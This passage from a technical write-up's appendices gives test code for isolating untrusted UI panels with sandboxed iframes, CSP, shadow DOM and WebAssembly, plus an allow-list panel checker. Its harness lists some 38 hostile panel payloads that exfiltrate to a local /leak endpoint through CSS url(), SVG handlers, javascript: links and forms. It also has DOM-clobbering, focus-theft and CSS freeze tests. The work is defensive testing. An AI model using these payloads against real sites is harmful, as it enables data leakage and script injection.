        let mem = c.get_export("memory").unwrap().into_memory().unwrap();
        let mut b = vec![0u8; len as usize];
        mem.read(&c, ptr as usize, &mut b).unwrap();
        c.data_mut().push(String::from_utf8(b).unwrap());
    }).unwrap();
    let inst = linker.instantiate(&mut store, &module).unwrap().start(&mut store).unwrap();
    let mem = inst.get_memory(&store, "memory").unwrap();
    let alloc = inst.get_typed_func::<i32, i32>(&store, "alloc").unwrap();
    let recv = inst.get_typed_func::<(i32, i32), ()>(&store, "receive").unwrap();
    for m in ["{\"data\":{\"price\":\"3000\"}}", "{\"event\":\"size\",\"value\":\"2\"}", "{\"event\":\"buy\"}"] {
        let p = alloc.call(&mut store, m.len() as i32).unwrap();
        mem.write(&mut store, p as usize, m.as_bytes()).unwrap();
        recv.call(&mut store, (p, m.len() as i32)).unwrap();
    }
    for o in store.data() { println!("{o}"); }
}
```

### worker.js: the web host

```js
// The web's side of the crossing: load the file, hand it the one call. Same as native/src/main.rs.
let inst, mem;
const enc = new TextEncoder(), dec = new TextDecoder();
self.onmessage = async ({ data }) => {
  if (data.load) {
    const { instance } = await WebAssembly.instantiateStreaming(fetch(data.load), {
      agx: { send: (p, n) => self.postMessage(dec.decode(new Uint8Array(mem.buffer, p, n).slice())) },
    });
    inst = instance; mem = inst.exports.memory;
    self.postMessage({ ready: true });
    return;
  }
  const b = enc.encode(data), p = inst.exports.alloc(b.length);
  new Uint8Array(mem.buffer).set(b, p);
  inst.exports.receive(p, b.length);
};
```

### shim.js: the plain script, which Experiment 2 broke

```js
let port;
const fill = (data) => { for (const el of document.querySelectorAll("[data-bind]")) { const k = el.getAttribute("data-bind"); if (k in data) el.textContent = data[k]; } };
const forward = (type, attr) => document.addEventListener(type, (e) => { const t = e.target.closest && e.target.closest("[" + attr + "]"); if (t && port) port.postMessage(JSON.stringify({ event: t.getAttribute(attr), value: t.value ?? "" })); }, true);
forward("click", "data-on-click"); forward("input", "data-on-input");
addEventListener("message", (e) => {
  if (e.ports[0]) { port = e.ports[0]; port.onmessage = (m) => {
    const d = m.data;
    if (d.set_data) fill(d.set_data);
    if (d.drive === "input") { const i = document.querySelector("[data-on-input]"); i.value = d.value; i.dispatchEvent(new Event("input", { bubbles: true })); }
    if (d.drive === "click") document.querySelector("[data-on-click]").click();
    if (d.peek) port.postMessage(JSON.stringify({ peeked: document.querySelector("[data-bind=total]").textContent }));
  }; port.postMessage(JSON.stringify({ shim: "ready" })); }
});
```

### run.js: the three designs

```js
// Runs in the app's page. Three ways of catching a panel's events with no panel JS.
const q = new URLSearchParams(location.search);
const PANEL = `<style>.b{color:#a00} input{background-image:url(/leak?css)}</style>
<img src="/leak?img" width=1 height=1>
<script>parent.postMessage("panel-script-ran","*");fetch("/leak?script")<\/script>
<button id=buy data-on-click=buy onclick="fetch('/leak?onclick');parent.postMessage('inline-ran','*')">Buy</button>
<a id=j href="javascript:fetch('/leak?jsurl')">x</a>
<input id=size data-on-input=size placeholder=size>
<p>Total <span data-bind=total>-</span></p>`;
const NET = "default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'";
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const seen = [];
addEventListener("message", (e) => { if (typeof e.data === "string") seen.push(e.data); });
function logic() {
  const w = new Worker("/worker.js");
  const out = [], ready = new Promise((r) => { w.onmessage = (m) => { if (m.data.ready) r(); else { out.push(m.data); w.after && w.after(JSON.parse(m.data)); } }; });
  w.postMessage({ load: "/logic.wasm" });
  return { w, out, ready };
}
const fillIn = (root, data) => { for (const el of root.querySelectorAll("[data-bind]")) { const k = el.getAttribute("data-bind"); if (k in data) el.textContent = data[k]; } };
function listen(root, L) {
  const f = (type, attr) => root.addEventListener(type, (e) => { const t = e.target.closest && e.target.closest("[" + attr + "]"); if (t) { L.fired = (L.fired || 0) + 1; L.w.postMessage(JSON.stringify({ event: t.getAttribute(attr), value: t.value ?? "" })); } }, true);
  f("click", "data-on-click"); f("input", "data-on-input");
}
async function frameA() {
  const f = document.createElement("iframe");
  f.setAttribute("sandbox", "allow-same-origin");
  f.id = "A"; f.srcdoc = `<meta http-equiv="Content-Security-Policy" content="${NET}">` + PANEL;
  const loaded = new Promise((r) => (f.onload = r));
  document.body.append(f); await loaded;
  const L = logic(); await L.ready; const d = f.contentDocument;
  L.w.after = (m) => { if (m.set_data) fillIn(d, m.set_data); };
  listen(d, L); L.w.postMessage('{"data":{"price":"3000"}}');
  const i = d.getElementById("size"); i.value = "2"; i.dispatchEvent(new Event("input", { bubbles: true }));
  await wait(150); d.getElementById("buy").click(); await wait(150);
  return { reach: !!d, listenerFired: L.fired || 0, total: d.querySelector("[data-bind=total]").textContent, out: L.out };
}
async function frameB(hash) {
  const f = document.createElement("iframe");
  f.setAttribute("sandbox", "allow-scripts");
  f.id = "B"; const shim = await (await fetch("/shim.js")).text();
  f.srcdoc = `<meta http-equiv="Content-Security-Policy" content="${NET}; script-src '${hash}'">` + PANEL + `<script>${shim}<\/script>`;
  const loaded = new Promise((r) => (f.onload = r));
  document.body.append(f); await loaded;
  const L = logic(); await L.ready;
  const ch = new MessageChannel(); let peek, shimReady = false;
  ch.port1.onmessage = (m) => { const j = JSON.parse(m.data); if (j.shim) shimReady = true; else if ("peeked" in j) peek = j.peeked; else { L.fired = (L.fired || 0) + 1; L.w.postMessage(m.data); } };
  L.w.after = (m) => { if (m.set_data) ch.port1.postMessage(m); };
  f.contentWindow.postMessage("port", "*", [ch.port2]);
  await wait(100); L.w.postMessage('{"data":{"price":"3000"}}');
  ch.port1.postMessage({ drive: "input", value: "2" }); await wait(150);
  ch.port1.postMessage({ drive: "click" }); await wait(150);
  ch.port1.postMessage({ peek: true }); await wait(100);
  let reach = true; try { reach = !!f.contentDocument; } catch { reach = false; }
  return { shimRan: shimReady, parentCanReachFrame: reach, listenerFired: L.fired || 0, total: peek, out: L.out };
}
async function shadowC() {
  const host = document.createElement("div"); host.id = "C"; document.body.append(host);
  const root = host.attachShadow({ mode: "closed" }); root.innerHTML = PANEL;
  const L = logic(); await L.ready;
  L.w.after = (m) => { if (m.set_data) fillIn(root, m.set_data); };
  listen(root, L); L.w.postMessage('{"data":{"price":"3000"}}');
  const i = root.getElementById("size"); i.value = "2"; i.dispatchEvent(new Event("input", { bubbles: true }));
  await wait(150); root.getElementById("buy").click(); await wait(150);
  return { listenerFired: L.fired || 0, total: root.querySelector("[data-bind=total]").textContent, out: L.out };
}
(async () => {
  const which = q.get("v"), r = {};
  const run = { A: frameA, B: () => frameB(q.get("hash")), C: shadowC }[which];
  try { Object.assign(r, await run()); } catch (e) { r.error = String(e); }
  await wait(300);
  r.panelMessages = seen;
  await fetch("/report", { method: "POST", body: JSON.stringify({ v: which, ua: navigator.userAgent, ...r }) });
  document.title = "done " + which;
})();
```

### server.js

```js
import { createHash } from "crypto";
const dir = import.meta.dir, leaks = {}, reports = [];
const shim = await Bun.file(dir + "/shim.js").text();
const hash = "sha256-" + createHash("sha256").update(shim).digest("base64");
const page = (v, csp) => new Response(`<!doctype html><meta charset=utf-8>${csp ? `<meta http-equiv="Content-Security-Policy" content="${csp}">` : ""}<title>run ${v}</title><body><script src="/run.js"></script>`, { headers: { "content-type": "text/html" } });
const server = Bun.serve({ port: 0, hostname: "127.0.0.1", async fetch(req) {
  const u = new URL(req.url), p = u.pathname;
  if (p === "/leak") { const k = u.search.slice(1) + "@" + (req.headers.get("referer") || "?").replace(/^.*[?]v=(.).*$/, "$1"); leaks[k] = (leaks[k] || 0) + 1; return new Response(""); }
  if (p === "/report") { reports.push(await req.json()); await Bun.write(dir + "/results.json", JSON.stringify({ reports, leaks }, null, 1)); return new Response("ok"); }
  if (p === "/all") return new Response(JSON.stringify({ reports, leaks }), { headers: { "content-type": "application/json" } });
  if (p === "/a" || p === "/b") return page(p === "/a" ? "A" : "B");
  if (p === "/c") return page("C", "script-src 'self' 'wasm-unsafe-eval'; img-src 'none'; connect-src 'self'; style-src 'unsafe-inline'; worker-src 'self'");
  if (p === "/hash") return new Response(hash);
  if (p === "/logic.wasm") return new Response(Bun.file(dir + "/logic.wasm"), { headers: { "content-type": "application/wasm" } });
  return new Response(Bun.file(dir + p), { headers: { "content-type": p.endsWith(".js") ? "text/javascript" : "text/plain" } });
} });
await Bun.write(dir + "/port", String(server.port));
setTimeout(() => process.exit(0), 20 * 60 * 1000);
```

## Appendix B: Experiment 2, hostile panels

### hard.js: the hardened script, the starting point

```js
const Q = Document.prototype.querySelectorAll, G = Document.prototype.getElementById, C = Element.prototype.closest, A = Element.prototype.getAttribute, T = Object.getOwnPropertyDescriptor(Node.prototype, "textContent").set, K = HTMLElement.prototype.click, has = Object.hasOwn;
let port;
const fill = (data) => { for (const el of Q.call(document, "[data-bind]")) { const k = A.call(el, "data-bind"); if (has(data, k)) T.call(el, String(data[k])); } };
document.addEventListener("click", (e) => { const t = C.call(e.target, "[data-on-click]"); if (t && port) port.postMessage({ event: A.call(t, "data-on-click") }); }, true);
addEventListener("message", (e) => { if (e.ports[0] && !port) { port = e.ports[0]; port.onmessage = (m) => { const d = m.data; if (d.set_data) fill(d.set_data); if (d.click) { const g = G.call(document, "go"); if (g) K.call(g); } if (d.peek) { const s = Q.call(document, "[data-bind=total]")[0]; port.postMessage({ peeked: s && s.textContent }); } }; port.postMessage({ ready: 1 }); } });
```

### naive.js: the plain script it was compared with

```js
let port;
const fill = (data) => { for (const el of document.querySelectorAll("[data-bind]")) { const k = el.getAttribute("data-bind"); if (k in data) el.textContent = data[k]; } };
document.addEventListener("click", (e) => { const t = e.target.closest && e.target.closest("[data-on-click]"); if (t && port) port.postMessage({ event: t.getAttribute("data-on-click") }); }, true);
addEventListener("message", (e) => { if (e.ports[0]) { port = e.ports[0]; port.onmessage = (m) => { const d = m.data; if (d.set_data) fill(d.set_data); if (d.click) { const g = document.getElementById("go"); if (g) g.click(); } if (d.peek) { const s = document.querySelector("[data-bind=total]"); port.postMessage({ peeked: s && s.textContent }); } }; port.postMessage({ ready: 1 }); } });
```

### run.js: all 38 panels and the measurements

```js
const q = new URLSearchParams(location.search), RUN = q.get("run");
const L = (c) => `/leak?run=${RUN}&c=${c}`;
const P = (name, html, click) => ({ name, html, click });
const css = (c, rule) => P(c, `<style>${rule.replaceAll("@L", L(c))}</style><div class=x>x</div><input class=x value=abc>`);
const CASES = [
 css("css-background", ".x{background:url(@L)}"),
 css("css-attr-selector", "input[value^=a]{background:url(@L)}"),
 css("css-import", "@import url(@L);"),
 css("css-font-face", "@font-face{font-family:f;src:url(@L)} .x{font-family:f}"),
 css("css-image-set", ".x{background-image:image-set(url(@L) 1x)}"),
 css("css-cursor", ".x{cursor:url(@L),auto}"),
 css("css-list-style", "div{display:list-item;list-style-image:url(@L)}"),
 css("css-border-image", ".x{border:5px solid;border-image:url(@L) 1}"),
 css("css-mask", ".x{mask-image:url(@L)}"),
 css("css-content", ".x::before{content:url(@L)}"),
 css("css-filter", ".x{filter:url(@L#f)}"),
 P("link-stylesheet", `<link rel=stylesheet href="${L("link-stylesheet")}">`),
 P("link-prefetch", `<link rel=prefetch href="${L("link-prefetch")}">`),
 P("link-preload", `<link rel=preload as=image href="${L("link-preload")}">`),
 P("img", `<img src="${L("img")}">`),
 P("video-poster", `<video poster="${L("video-poster")}"></video>`),
 P("audio", `<audio autoplay src="${L("audio")}"></audio>`),
 P("object", `<object data="${L("object")}"></object>`),
 P("embed", `<embed src="${L("embed")}">`),
 P("nested-frame-remote", `<iframe src="/escape?run=${RUN}&c=nested-frame-remote"></iframe>`),
 P("nested-srcdoc-script", `<iframe srcdoc="<script>fetch('${L("nested-srcdoc-script")}',{mode:'no-cors'})<\/script>"></iframe>`),
 P("svg-script", `<svg><script>fetch('${L("svg-script")}',{mode:'no-cors'})<\/script></svg>`),
 P("svg-onload", `<svg onload="fetch('${L("svg-onload")}',{mode:'no-cors'})"></svg>`),
 P("svg-animate", `<svg><animate attributeName=x dur=1s onbegin="fetch('${L("svg-animate")}',{mode:'no-cors'})"/></svg>`),
 P("svg-image", `<svg><image href="${L("svg-image")}"/></svg>`),
 P("svg-use", `<svg><use href="${L("svg-use")}#a"/></svg>`),
 P("foreignobject", `<svg><foreignObject><img src=x onerror="fetch('${L("foreignobject")}',{mode:'no-cors'})"></foreignObject></svg>`),
 P("inline-handler", `<img src=x onerror="fetch('${L("inline-handler")}',{mode:'no-cors'})">`),
 P("second-script-tag", `<script>fetch('${L("second-script-tag")}',{mode:'no-cors'})<\/script>`),
 P("meta-refresh", `<meta http-equiv=refresh content="0;url=/escape?run=${RUN}&c=meta-refresh">`),
 P("meta-csp-loosen", `<meta http-equiv=Content-Security-Policy content="default-src *; script-src * 'unsafe-inline'"><script>fetch('${L("meta-csp-loosen")}',{mode:'no-cors'})<\/script>`),
 P("base-href", `<base href="/escape/"><a id=go href="x">x</a>`, true),
 P("link-click", `<a id=go href="/escape?run=${RUN}&c=link-click">x</a>`, true),
 P("link-ping", `<a id=go href="#" ping="${L("link-ping")}">x</a>`, true),
 P("link-blank", `<a id=go target=_blank href="/escape?run=${RUN}&c=link-blank">x</a>`, true),
 P("js-url", `<a id=go href="javascript:fetch('${L("js-url")}',{mode:'no-cors'})">x</a>`, true),
 P("form-get", `<form action="${L("form-get")}"><button id=go>x</button></form>`, true),
 P("form-self-post", `<form method=post action="/escape?run=${RUN}&c=form-self-post"><button id=go>x</button></form>`, true),
];
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const NET = q.get("control") ? "style-src 'unsafe-inline'" : "default-src 'none'; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'";
async function frame(html, shim, hash, { onmsg } = {}) {
  const f = document.createElement("iframe");
  f.setAttribute("sandbox", "allow-scripts");
  f.srcdoc = `<!doctype html><meta http-equiv="Content-Security-Policy" content="${NET}; script-src '${hash}'"><script>${shim}<\/script>` + html;
  let loads = 0; const first = new Promise((r) => (f.onload = () => { loads++; r(); }));
  document.body.append(f); await Promise.race([first, wait(1500)]);
  const ch = new MessageChannel(); ch.port1.onmessage = (m) => onmsg && onmsg(m.data);
  try { f.contentWindow.postMessage("port", "*", [ch.port2]); } catch {}
  return { f, port: ch.port1, loads: () => loads };
}
(async () => {
  const [naive, hard] = await Promise.all(["/naive.js", "/hard.js"].map((u) => fetch(u).then((r) => r.text())));
  const hN = await (await fetch("/hash?f=naive.js")).text(), hH = await (await fetch("/hash?f=hard.js")).text();
  const out = { run: RUN, ua: navigator.userAgent, frameLoads: {} };
  for (const c of CASES) {
    const { f, port, loads } = await frame(c.html, hard, hH);
    await wait(150); if (c.click) port.postMessage({ click: 1 }); await wait(450);
    out.frameLoads[c.name] = loads(); f.remove();
  }
  // Shim clobbering: can panel markup break our own script?
  const CLOB = `<img name=querySelectorAll><img name=getElementById><form id=go data-on-click=buy><input name=closest><input name=getAttribute><input name=click></form><span data-bind=total>-</span>`;
  out.clobber = {};
  for (const [n, s, h] of [["naive", naive, hN], ["hardened", hard, hH]]) {
    const got = {}; const { f, port } = await frame(CLOB, s, h, { onmsg: (d) => Object.assign(got, d) });
    await wait(150); port.postMessage({ set_data: { total: "ok", constructor: "bad" } }); port.postMessage({ click: 1 }); await wait(100); port.postMessage({ peek: 1 }); await wait(250);
    out.clobber[n] = { filled: got.peeked ?? null, event: got.event ?? null }; f.remove();
  }
  const PROTO = `<span data-bind=constructor>-</span><span data-bind=total>-</span>`;
  out.proto = {};
  // Focus theft: a panel with autofocus against the app's own focused field.
  const inp = document.createElement("input"); document.body.append(inp); inp.focus();
  const { f: ff } = await frame(`<input autofocus>`, hard, hH); await wait(400);
  out.focusStolen = document.activeElement !== inp; ff.remove(); inp.remove();
  // CSS against the app's main thread: how long is the app frozen?
  let rows = ""; for (let i = 0; i < 12000; i++) rows += `<div class=r${i % 50}><span>${i}</span></div>`;
  const HEAVY = `<style>div:has(span:nth-last-child(1)):not(:has(b)) span{filter:blur(40px);box-shadow:0 0 200px 100px red;width:calc(1px + 1px)} @keyframes k{to{transform:rotate(1turn)}} span{animation:k .01s infinite}</style>` + rows;
  let worst = 0, last = performance.now(), going = true; const tick = () => { const n = performance.now(); worst = Math.max(worst, n - last); last = n; if (going) setTimeout(tick, 5); }; tick();
  const t0 = performance.now(); const { f: hf } = await frame(HEAVY, hard, hH); const loadMs = performance.now() - t0; await wait(2500); going = false;
  out.heavy = { loadMs: Math.round(loadMs), worstAppFreezeMs: Math.round(worst) }; hf.remove();
  await fetch("/report", { method: "POST", body: JSON.stringify(out) });
  document.title = "done";
})();
```

### server.js

```js
import { createHash } from "crypto";
const dir = import.meta.dir, hits = {}, reports = [];
const save = () => Bun.write(dir + "/results.json", JSON.stringify({ reports, hits }, null, 1));
const server = Bun.serve({ port: 0, hostname: "127.0.0.1", async fetch(req) {
  const u = new URL(req.url), p = u.pathname, run = u.searchParams.get("run"), c = u.searchParams.get("c");
  const hit = (k) => { (hits[run] ??= {})[k] = ((hits[run] ??= {})[k] || 0) + 1; save(); };
  if (p === "/leak") { hit(c); return new Response("", { headers: { "access-control-allow-origin": "*" } }); }
  if (p.startsWith("/escape")) { if (run) hit("navigated:" + c); return new Response(`<!doctype html><script>fetch("/leak?run=${run}&c=script-ran-after:${c}",{mode:"no-cors"})</script>`, { headers: { "content-type": "text/html" } }); }
  if (p === "/run") { const g = u.searchParams.get("guard") === "1"; return new Response(`<!doctype html><meta charset=utf-8><title>run</title><body><script src="/run.js"></script>`, { headers: { "content-type": "text/html", ...(g ? { "content-security-policy": "frame-src 'none'" } : {}) } }); }
  if (p === "/hash") { const s = await Bun.file(dir + "/" + u.searchParams.get("f")).text(); return new Response("sha256-" + createHash("sha256").update(s).digest("base64")); }
  if (p === "/report") { reports.push(await req.json()); await save(); return new Response("ok"); }
  if (p === "/all") return Response.json({ reports, hits });
  if (p === "/favicon.ico") return new Response("");
  return new Response(Bun.file(dir + p), { headers: { "content-type": "text/javascript" } });
} });
await Bun.write(dir + "/port", String(server.port));
setTimeout(() => process.exit(0), 25 * 60 * 1000);
```

## Appendix C: Experiment 3, U0

Run with Bun. `parse5` 7.3.0 and `postcss` 8.5.30 go in `node_modules`. `web/naive.js` is Appendix B's plain script, with `type` added to its messages. Order: `bun run fuzz.ts 1 200000`, then `bun run run.ts chrome generic`, `firefox generic`, `chrome,firefox custom`, `extra`, `xsite`; set `FRAMECTX=1` for Firefox's `xsite`. This is test code, not the code to ship.

### check.ts: the check

```ts
// The host's panel check, throwaway. Allow-list per docs/project/thread-ui-plan.mdx "What a panel may contain".
import { parseFragment, serialize, defaultTreeAdapter as ta, html as H5 } from "parse5";
import postcss from "postcss";
export const LIMITS = { html: 256 * 1024, css: 64 * 1024, nodes: 5000, depth: 64, shadowBlur: 64, calcDepth: 4, rules: 2000 };
const TAGS = new Set("div span p h1 h2 h3 h4 h5 h6 ul ol li section header footer strong em small br hr pre code details summary button label input textarea".split(" "));
const INPUT = new Set(["text", "number", "checkbox", "radio"]);
const ATTRS = new Set("class value placeholder min max step checked disabled readonly role type".split(" "));
const BRIDGE = new Set("data-bind data-each data-if data-state data-on-click data-on-input data-ask".split(" "));
const KEY = /^[A-Za-z][A-Za-z0-9_-]{0,63}$/; const BANNED_KEYS = new Set(["constructor", "prototype", "toString", "valueOf", "hasOwnProperty"]);
const CONTROL = /[\u0000-\u0008\u000B\u000E-\u001F\u007F‎‏‪-‮⁦-⁩]/;
const PROPS = new Set("display flex flex-direction flex-wrap flex-grow flex-shrink flex-basis align-items align-self align-content justify-content justify-items justify-self order gap row-gap column-gap grid grid-template-columns grid-template-rows grid-column grid-row grid-auto-flow grid-auto-rows grid-auto-columns width height min-width min-height max-width max-height margin margin-top margin-right margin-bottom margin-left padding padding-top padding-right padding-bottom padding-left box-sizing overflow overflow-x overflow-y position top right bottom left z-index color background background-color opacity border border-top border-right border-bottom border-left border-width border-style border-color border-radius box-shadow font-size font-weight font-style font-variant-numeric font-family line-height letter-spacing text-align text-decoration text-transform text-overflow white-space word-break vertical-align visibility transform transform-origin".split(" "));
const FUNCS = new Set("calc var rgb rgba hsl hsla repeat minmax translate translateX translateY scale scaleX scaleY rotate skew skewX skewY matrix".split(" "));
const COMPOUND = /^(?:[a-z][a-z0-9]*)?(?:\.[A-Za-z_][A-Za-z0-9_-]*|\[data-state="[A-Za-z0-9_-]+"\]|:hover|:focus|:first-child|:last-child)*$/;
export type Result = { ok: boolean; reasons: string[]; canonical?: string; tree?: any };
function checkSelector(sel: string, r: string[]) {
  for (const one of sel.split(",")) {
    const s = one.trim(); if (!s) { r.push("empty selector"); continue; }
    if (s.length > 200) r.push("selector too long");
    for (const part of s.split(/\s*>\s*|\s+/)) {
      if (!part || !COMPOUND.test(part)) r.push(`selector refused: ${s}`);
      else { const tag = part.match(/^[a-z][a-z0-9]*/); if (tag && !TAGS.has(tag[0])) r.push(`selector tag refused: ${tag[0]}`); }
    }
  }
}
function checkValue(prop: string, v: string, r: string[]) {
  const low = v.toLowerCase();
  if (/[\\"'@<>]|\/\*|url|image|src|attr|element|paint|expression|:/.test(low)) r.push(`value refused: ${prop}: ${v}`);
  let d = 0, max = 0; for (const c of v) { if (c === "(") max = Math.max(max, ++d); if (c === ")") d--; } if (d !== 0) r.push("unbalanced value"); if (max > LIMITS.calcDepth) r.push("value nested too deeply");
  for (const m of low.matchAll(/([a-z-]+)\(/g)) if (![...FUNCS].some((f) => f.toLowerCase() === m[1])) r.push(`function refused: ${m[1]}`);
  for (const m of v.matchAll(/var\(\s*([^),]+)/g)) if (!/^--agx-[a-z0-9-]+$/.test(m[1].trim())) r.push(`var refused: ${m[1]}`);
  if (prop === "position" && /fixed|sticky/.test(low)) r.push(`position refused: ${v}`);
  if (prop === "font-family" && !/^var\(--agx-[a-z0-9-]+\)$/.test(v.trim())) r.push("font-family must be an app token");
  if (prop === "overflow" || prop === "overflow-x" || prop === "overflow-y") if (!/^(scroll|hidden|auto|visible)$/.test(low.trim())) r.push(`overflow refused: ${v}`);
  if (prop === "box-shadow") { const px = [...low.matchAll(/(-?[\d.]+)(px|em|rem|vw|vh|%)?/g)]; for (const m of px) if (Math.abs(parseFloat(m[1])) > LIMITS.shadowBlur) r.push(`box-shadow too big: ${v}`); if ((low.match(/,/g) || []).length > 3 && !/rgb|hsl/.test(low)) r.push("too many shadows"); }
  if (!/^[a-zA-Z0-9\s#%.,()+*\/_-]*$/.test(v)) r.push(`value characters refused: ${prop}: ${v}`);
}
export function checkCss(css: string, r: string[]): string {
  if (css.length > LIMITS.css) { r.push("css too big"); return ""; }
  if (/\\/.test(css)) { r.push("css escape refused"); return ""; }
  if (/[^\x09\x0a\x0d\x20-\x7e]/.test(css)) { r.push("css non-ascii refused"); return ""; }
  let root; try { root = postcss.parse(css); } catch (e: any) { r.push("css parse error: " + e.reason); return ""; }
  const out: string[] = []; let rules = 0;
  root.each((n: any) => {
    if (n.type === "comment") return;
    if (n.type !== "rule") { r.push(`at-rule refused: @${n.name}`); return; }
    if (++rules > LIMITS.rules) { r.push("too many rules"); return; }
    checkSelector(n.selector, r); const decls: string[] = [];
    n.each((d: any) => {
      if (d.type === "comment") return;
      if (d.type !== "decl") { r.push("nested rule refused"); return; }
      const p = d.prop.toLowerCase();
      if (!PROPS.has(p)) { r.push(`property refused: ${d.prop}`); return; }
      checkValue(p, d.value, r); decls.push(`${p}:${d.value.trim()}${d.important ? " !important" : ""}`);
    });
    out.push(`${n.selector.trim().replace(/\s+/g, " ")}{${decls.join(";")}}`);
  });
  return out.join("\n");
}
const shape = (n: any): any => n.nodeName === "#text" ? { t: n.value } : n.nodeName === "#comment" ? { c: n.data } : { n: n.tagName, ns: n.namespaceURI, a: (n.attrs || []).map((a: any) => [a.name, a.value]).sort(), k: (n.content ? n.content.childNodes : n.childNodes || []).map(shape) };
export const treeOf = (frag: any) => (frag.childNodes || []).map(shape);
const ctx = () => ta.createElement("body", H5.NS.HTML, []);
export const parseBody = (s: string, onError?: (e: any) => void) => parseFragment(ctx(), s, { onParseError: onError ?? null } as any);
export function checkPanel(input: string, opts: { strictParse?: boolean } = {}): Result {
  const reasons: string[] = []; const strict = opts.strictParse !== false;
  if (input.length > LIMITS.html) return { ok: false, reasons: ["html too big"] };
  if (CONTROL.test(input)) reasons.push("control character refused");
  const frag: any = parseBody(input, strict ? (e: any) => reasons.push(`parse error: ${e.code}`) : undefined);
  let nodes = 0, css = "";
  const styles: any[] = [];
  frag.childNodes = frag.childNodes.filter((n: any) => { if (n.tagName === "style") { styles.push(n); return false; } return true; });
  if (styles.length > 1) reasons.push("more than one style");
  if (styles[0]) { if (styles[0].attrs.length) reasons.push("style attributes refused"); css = checkCss(styles[0].childNodes.map((c: any) => c.value).join(""), reasons); }
  const walk = (n: any, depth: number, parent: any) => {
    if (++nodes > LIMITS.nodes) { reasons.push("too many nodes"); return; }
    if (depth > LIMITS.depth) { reasons.push("too deep"); return; }
    if (n.nodeName === "#text") return;
    if (n.nodeName === "#comment") { reasons.push("comment refused"); return; }
    if (n.namespaceURI !== H5.NS.HTML) { reasons.push(`foreign content refused: ${n.tagName}`); return; }
    if (!TAGS.has(n.tagName)) { reasons.push(`tag refused: ${n.tagName}`); return; }
    const names = new Set(n.attrs.map((a: any) => a.name));
    for (const a of n.attrs) {
      const nm = a.name;
      if (a.prefix || a.namespace) { reasons.push(`namespaced attribute refused: ${nm}`); continue; }
      if (BRIDGE.has(nm)) {
        if (!KEY.test(a.value) || BANNED_KEYS.has(a.value)) reasons.push(`bridge value refused: ${nm}=${a.value}`);
        if (nm === "data-ask" && !["trade", "connect"].includes(a.value)) reasons.push(`ask refused: ${a.value}`);
        continue;
      }
      if (nm.startsWith("aria-") && /^aria-[a-z]+$/.test(nm)) continue;
      if (nm.startsWith("data-") && /^data-[a-z][a-z0-9-]{0,30}$/.test(nm) && names.has("data-ask")) continue;
      if (nm === "autocomplete" && a.value === "off" && (n.tagName === "input" || n.tagName === "textarea")) continue;
      if (!ATTRS.has(nm)) { reasons.push(`attribute refused: ${nm}`); continue; }
      if (nm === "type") { const allowed = n.tagName === "input" ? INPUT.has(a.value.toLowerCase()) : n.tagName === "button" ? a.value === "button" : false; if (!allowed) reasons.push(`type refused: ${a.value}`); }
      if (nm === "class" && !/^[A-Za-z0-9_ -]*$/.test(a.value)) reasons.push("class characters refused");
    }
    if (n.tagName === "input" || n.tagName === "textarea") { n.attrs = n.attrs.filter((a: any) => a.name !== "autocomplete"); n.attrs.push({ name: "autocomplete", value: "off" }); }
    if (n.tagName === "button" && !names.has("type")) n.attrs.push({ name: "type", value: "button" });
    if ((n.tagName === "pre" || n.tagName === "textarea") && n.childNodes[0]?.value?.startsWith("\n")) reasons.push("leading newline refused");
    n.attrs.sort((x: any, y: any) => (x.name < y.name ? -1 : 1));
    for (const c of n.childNodes) walk(c, depth + 1, n);
  };
  for (const c of frag.childNodes) walk(c, 1, frag);
  if (reasons.length) return { ok: false, reasons };
  const body = serialize(frag), canonical = (css ? `<style>${css}</style>` : "") + body;
  // Self-check: what is drawn must be what was checked.
  const again: any = parseBody(canonical); const tree = JSON.stringify(treeOf(frag));
  const againBody = { ...again, childNodes: again.childNodes.filter((n: any) => n.tagName !== "style") };
  if (JSON.stringify(treeOf(againBody)) !== tree) return { ok: false, reasons: ["canonical form re-parses differently"] };
  return { ok: true, reasons: [], canonical, tree: treeOf(frag) };
}
// The logic check: only agx.send, must declare a memory maximum, 2 MB, no start function.
export function checkLogic(bytes: Uint8Array): { ok: boolean; reasons: string[] } {
  const r: string[] = []; if (bytes.length > 2 * 1024 * 1024) { r.push("module too big"); return { ok: false, reasons: r }; }
  let mod: WebAssembly.Module; try { mod = new WebAssembly.Module(bytes); } catch { return { ok: false, reasons: ["not valid wasm"] }; }
  for (const i of WebAssembly.Module.imports(mod)) if (!(i.module === "agx" && i.name === "send" && i.kind === "function")) r.push(`import refused: ${i.module}.${i.name}`);
  const ex = WebAssembly.Module.exports(mod).map((e) => e.name + ":" + e.kind).sort().join();
  if (ex !== "alloc:function,memory:memory,receive:function") r.push("exports must be exactly memory, alloc, receive");
  let p = 8; const leb = () => { let v = 0, s = 0, b; do { b = bytes[p++]; v |= (b & 127) << s; s += 7; } while (b & 128); return v >>> 0; };
  let sawMem = false;
  while (p < bytes.length) {
    const id = bytes[p++], len = leb(), end = p + len;
    if (id === 8) r.push("start function refused");
    if (id === 5) { sawMem = true; const n = leb(); for (let i = 0; i < n; i++) { const fl = bytes[p++]; const min = leb(); if (!(fl & 1)) r.push("memory must declare a maximum"); else { const max = leb(); if (max * 65536 > 32 * 1024 * 1024) r.push("memory maximum over 32 MB"); } if (min * 65536 > 32 * 1024 * 1024) r.push("memory minimum over 32 MB"); } }
    p = end;
  }
  if (!sawMem) r.push("memory must be defined by the module");
  return { ok: r.length === 0, reasons: r };
}
```

### web/hard.js: the hardened script, replacing Appendix B's

```js
(() => {
  const D = Document.prototype, E = Element.prototype, N = Node.prototype, ET = EventTarget.prototype;
  const Q = E.querySelectorAll, DQ = D.querySelectorAll, C = E.closest, A = E.getAttribute, S = E.setAttribute, R = E.removeAttribute, H = Object.hasOwn;
  const text = Object.getOwnPropertyDescriptor(N, "textContent").set, readText = Object.getOwnPropertyDescriptor(N, "textContent").get;
  const clone = N.cloneNode, append = N.appendChild, first = Object.getOwnPropertyDescriptor(E, "firstElementChild").get, rm = E.remove;
  const inVal = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value").get, taVal = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, "value").get;
  const on = ET.addEventListener, P = window.parent, doc = document, TA = HTMLTextAreaElement, IN = HTMLInputElement;
  const MAX = 2000, tpl = new WeakMap(), stateKey = new WeakMap(); let port = null;
  const prim = (v) => typeof v === "string" || typeof v === "number" || typeof v === "boolean";
